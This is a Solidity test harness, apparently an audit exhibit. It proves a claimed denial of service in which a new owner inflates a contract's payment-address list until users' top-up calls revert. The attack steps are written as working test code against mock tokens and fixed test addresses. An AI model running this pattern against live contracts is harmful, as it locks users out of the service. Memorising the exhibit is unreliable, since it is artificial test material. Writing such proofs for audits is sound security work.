// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address user1 = address(0x1111);
        address user2 = address(0x2222);
        uint256 amount = 100e18;

        // Setup: enable mockToken as payment address
        blueprint.addPaymentAddress(address(mockToken));

        // Fund and approve users
        mockToken.mint(user1, amount);
        mockToken.mint(user2, amount);
        vm.prank(user1);
        mockToken.approve(address(blueprint), amount);
        vm.prank(user2);
        mockToken.approve(address(blueprint), amount);

        address ownerAttacker = address(0xB0B);
        _attacker(ownerAttacker);
        _protocol(address(blueprint));
        _victim(user1);
        _victim(user2);

        // Probe before attack: user1 userTopUp
        vm.startPrank(user1);
        bool okBefore = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), amount)
        );
        vm.stopPrank();
        assertTrue(okBefore, "before failed");

        // Transfer ownership to attacker and inflate paymentAddressesMp
        blueprint.transferOwnership(ownerAttacker);
        vm.startPrank(ownerAttacker);
        for (uint256 i = 0; i < 100; i++) {
            blueprint.addPaymentAddress(address(uint160(i + 1)));
        }
        vm.stopPrank();

        // Probe after attack with fresh user
        vm.startPrank(user2);
        bool okAfter = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), amount)
        );
        vm.stopPrank();

        // Claim says userTopUp is blocked by enumeration DoS; assert it reverts
        assertFalse(okAfter, "userTopUp still works after inflation");
    }
}
